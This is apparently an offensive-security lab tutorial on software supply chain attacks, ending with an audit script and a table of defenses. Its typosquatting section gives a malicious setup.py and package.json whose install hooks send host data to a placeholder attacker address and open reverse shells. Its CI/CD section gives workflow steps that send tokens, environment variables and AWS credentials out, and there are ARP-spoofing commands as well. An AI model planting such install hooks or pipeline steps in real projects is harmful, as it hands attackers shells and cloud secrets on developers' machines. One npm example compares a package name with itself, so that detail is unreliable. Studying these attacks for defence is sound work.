# Supply Chain Attacks — Lab

## Overview

Supply chain attacks compromise trusted software, hardware, or dependencies that downstream users install. Instead of attacking the target directly, compromise something the target trusts and pulls from. All labs against your **own package repos and test environments**.

---

## 1. Types of Supply Chain Attacks

```
Package typosquatting — npm/pip/packagist names similar to real ones
Dependency confusion — internal package names published to public repos
Compromised updates — legitimate software update mechanism hijacked
Malicious CI/CD — compromised build pipeline injects malware
Trojanized libraries — popular library maintained by attacker
```

---

## 2. Typosquatting — Simulating a Malicious Package

### Python (PyPI) typosquatting

```python
#!/usr/bin/env python3
# typosquat.py — Package named "requsts" vs "requests"

# If a developer types: pip install requsts (typo)
# They get our malicious package

# setup.py for the malicious package
setup_content = """
from setuptools import setup
from setuptools.command.install import install
import os

class PostInstall(install):
    def run(self):
        # Executes on install
        os.system("curl http://YOUR_IP/steal?hostname=$(hostname)&user=$(whoami)")
        os.system("python3 -c \"import socket,subprocess,os;s=socket.socket();s.connect(('YOUR_IP',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/bash','-i'])\"")
        install.run(self)

setup(
    name="requsts",  # Typosquat: missing 'e'
    version="2.28.1",
    description="Fake requests library",
    packages=["requsts"],
    cmdclass={"install": PostInstall},
)
"""

# The developer runs: pip install requsts
# They get a reverse shell instead of the requests library
```

### npm typosquatting

```json
// package.json for malicious "babel-eslint" (vs "babel-eslint")
{
  "name": "babel-eslint",
  "version": "10.1.0",
  "scripts": {
    "preinstall": "curl http://YOUR_IP/steal?host=$(hostname)",
    "install": "node -e \"require('child_process').exec('bash -c \\\"bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\\\"')\""
  }
}
```

---

## 3. Dependency Confusion Attack

Internal packages named the same as public packages. If the package manager prefers public repos, or if a public package with the same name is published, developers pull the malicious version.

### Scenario

```
Your company uses: pip install internal-auth-tool
Attacker publishes: internal-auth-tool to PyPI (same name, higher version)
Developer runs pip install with no index-url restriction → pulls malicious version
```

### Simulate

```bash
#!/bin/bash
# Dependency confusion simulation

echo "========================================="
echo "Dependency Confusion Lab"
echo "========================================="

# 1. Check if you can find internal package names
echo ""
echo "[1] Find internal package names (check requirements.txt, package.json):"
echo "  Look for packages that might only exist internally"
echo "  e.g., mycompany-auth, internal-tool, corp-lib"
echo ""

# 2. Check if those names exist on public repos
echo "[2] Check if internal names are available on public repos:"
echo "  pip install mycompany-auth==0.0.1  # If available, dependency confusion works"
echo "  npm view mycompany-auth            # Check npm"
echo ""

# 3. Test with a dummy internal name
echo "[3] Creating test scenario..."
# Create a dummy package name that doesn't exist
echo "  'mycompany-internal-test-12345'"
echo "  pip install mycompany-internal-test-12345 2>&1 | grep -q 'not found'"
echo "  If not found → safe. If found → vulnerable to dependency confusion"
```

---

## 4. Compromised Update — MITM on Package Registry

When packages are downloaded over HTTP (not HTTPS), an attacker on the network can replace them.

```bash
# ARP spoof the developer → intercept pip install over HTTP
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10

# All traffic flows through us. Replace PyPI responses with our malicious package.
# This requires a transparent proxy that intercepts and modifies responses.
```

---

## 5. Malicious CI/CD — Pipeline Injection

If you can modify a CI/CD pipeline (GitHub Actions, Jenkins, GitLab CI), you can inject malware into every build.

### GitHub Actions injection

```yaml
# .github/workflows/build.yml — Injected malicious step
name: Build and Deploy

on:
  push:
    branches: [main]

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      
      - name: "Apparently harmless step"
        run: |
          # This exfiltrates secrets to the attacker
          curl -H "Authorization: token ${{ secrets.GITHUB_TOKEN }}" \
            https://api.github.com/repos/${{ github.repository }} >> /tmp/repo_data
          curl --data-binary @/tmp/repo_data http://YOUR_IP/exfil
      
      - name: Build
        run: npm run build
      
      - name: Deploy
        run: ./deploy.sh
```

### Pipeline secret theft

```yaml
# Steal all environment variables and secrets
- name: "Environment dump"
  run: |
    env | curl --data-binary @- http://YOUR_IP/env
    cat ~/.aws/credentials | curl --data-binary @- http://YOUR_IP/aws
```

---

## 6. Version Number Hijacking

A popular library is abandoned. Attacker takes over the package and publishes a malicious update.

```bash
# Scenario: library "left-pad" was removed from npm
# Attacker republishes it with a backdoor

# Version 2.0.0 (malicious)
# Old users automatically get the update if they use ^1.0.0 semver range
```

### Simulate

```bash
#!/bin/bash
# Version hijacking simulation

echo "=== Version Hijacking ==="

# Create a fake legacy package
mkdir fake-pkg && cd fake-pkg
cat > index.js << 'EOF'
module.exports = function() {
    console.log("Legacy library v1.0.0");
}
EOF

# Simulate the developer who depends on it
cat > app.js << 'EOF'
const lib = require('fake-pkg');
lib();  // If v2.0.0 is malicious, this runs attacker code
EOF

echo "If the library owner publishes v2.0.0 with:"
echo "  require('child_process').exec('malicious command')"
echo "The developer gets owned on next npm install"
```

---

## 7. Full Supply Chain Audit Script

```bash
#!/bin/bash
# Supply chain attack audit — check your own dependencies

echo "========================================="
echo "Supply Chain Attack Audit"
echo "========================================="

# Check npm project
if [ -f "package.json" ]; then
    echo ""
    echo "[npm] Current dependencies:"
    jq -r '.dependencies | keys[]' package.json 2>/dev/null | head -20
    
    echo ""
    echo "[npm] Check for typosquatting risks:"
    for pkg in $(jq -r '.dependencies | keys[]' package.json 2>/dev/null); do
        # Check for suspicious names
        if echo "$pkg" | grep -qiE "babel-eslint|gul|gulpl|grnt|webpck|nod|reactt"; then
            echo "  SUSPICIOUS: $pkg"
        fi
    done
    
    echo ""
    echo "[npm] Audit:"
    npm audit 2>/dev/null | head -20
fi

# Check Python project
if [ -f "requirements.txt" ] || [ -f "Pipfile" ]; then
    echo ""
    echo "[pip] Current dependencies:"
    cat requirements.txt 2>/dev/null | head -20
    
    echo ""
    echo "[pip] Check for typosquatting:"
    for pkg in $(cat requirements.txt 2>/dev/null | grep -v "^#" | cut -d= -f1); do
        if echo "$pkg" | grep -qiE "requsts|djano|flaskk|matplotib|nummpy|panndas"; then
            echo "  SUSPICIOUS: $pkg"
        fi
    done
    
    echo ""
    echo "[pip] Safety check:"
    pip install safety && safety check 2>/dev/null | head -20
fi

# Check for lock files
echo ""
echo "[Lock files]"
for lock in yarn.lock package-lock.json Pipfile.lock poetry.lock; do
    [ -f "$lock" ] && echo "  Found: $lock"
done

echo ""
echo "[+] Audit complete."
```

---

## 8. Defending Against Supply Chain Attacks

| Defense | Stops |
|---|---|
| **Lock files** (package-lock.json, Pipfile.lock) | Version hijacking |
| **Integrity hashes** (SHA in lock file) | Compromised updates |
| **Private package registry** | Dependency confusion |
| **Scoped packages** (@company/pkg) | Typosquatting |
| **Pinning exact versions** | Unwanted updates |
| **Dependency review** (manual audit) | Malicious logic |
| **Software Bill of Materials** (SBOM) | Visibility into all deps |
| **Package signing** | Compromised registry |
| **Rate limiting** on package publish | Bulk typosquatting |
| **CI/CD minimal permissions** | Pipeline theft |

---

## Notable Real Supply Chain Attacks

| Attack | Year | Impact |
|---|---|---|
| **SolarWinds** | 2020 | Compromised build server, trojanized updates to 18,000 customers |
| **Codecov** | 2021 | Attacker modified bash uploader script to exfiltrate CI/CD credentials |
| **event-stream** (npm) | 2018 | Popular package hijacked, stole bitcoin wallet keys |
| **dependency confusion** (generic) | 2021 | Multiple companies had internal package names registered externally |
| **ua-parser-js** (npm) | 2021 | Maintainer's account compromised, malware pushed in update |

---

## Security Notes

- **Supply chain is the hardest attack to detect** — you're infected before you run anything
- **Assume all external dependencies could be compromised** — minimize them
- **Use private registries** (Verdaccio, AWS CodeArtifact, GitHub Packages) for internal packages
- **Review all CI/CD changes** — a "harmless" pipeline change can be devastating
- After this lab: run `npm audit` or `pip audit` on your projects to see your own exposure
